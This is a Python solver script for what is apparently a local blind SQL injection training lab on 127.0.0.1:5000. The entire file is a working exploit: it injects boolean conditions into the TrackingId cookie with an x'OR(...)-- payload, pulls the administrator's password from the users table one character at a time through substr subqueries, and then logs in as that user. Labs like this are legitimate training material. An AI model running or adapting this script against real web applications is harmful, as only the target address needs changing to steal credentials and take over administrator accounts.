# solve.py - solver for the local blind SQLi lab. Localhost use only.
import string
import requests

BASE = "http://127.0.0.1:5000"
CHARSET = string.ascii_letters + string.digits + "-_"
MAX_LEN = 64


def welcome_true(condition: str) -> bool:
    """Inject a condition into the TrackingId cookie; True if 'Welcome back' appears."""
    # The seed row never equals 'x', so the result depends only on the injected condition.
    payload = f"x'OR({condition})--"
    r = requests.get(BASE, headers={"Cookie": f"TrackingId={payload}"})
    return "Welcome back" in r.text


def extract_admin_password() -> str:
    password = ""
    for i in range(1, MAX_LEN + 1):
        found = None
        for ch in CHARSET:
            cond = f"(SELECT(substr(password,{i},1))FROM(users)WHERE(username='administrator'))='{ch}'"
            if welcome_true(cond):
                found = ch
                break
        if found is None:
            break  # no more characters, so the password is complete
        password += found
        print(f"[+] {password}")
    return password


def login(password: str) -> bool:
    r = requests.post(
        f"{BASE}/login",
        data={"username": "administrator", "password": password},
        allow_redirects=False,
    )
    return r.status_code == 302 and "session_user" in r.cookies


if __name__ == "__main__":
    pw = extract_admin_password()
    print(f"[*] Administrator password: {pw}")
    if login(pw):
        print("[+] Logged in as administrator. Lab solved.")
    else:
        print("[-] Login failed. Check that the server is running.")
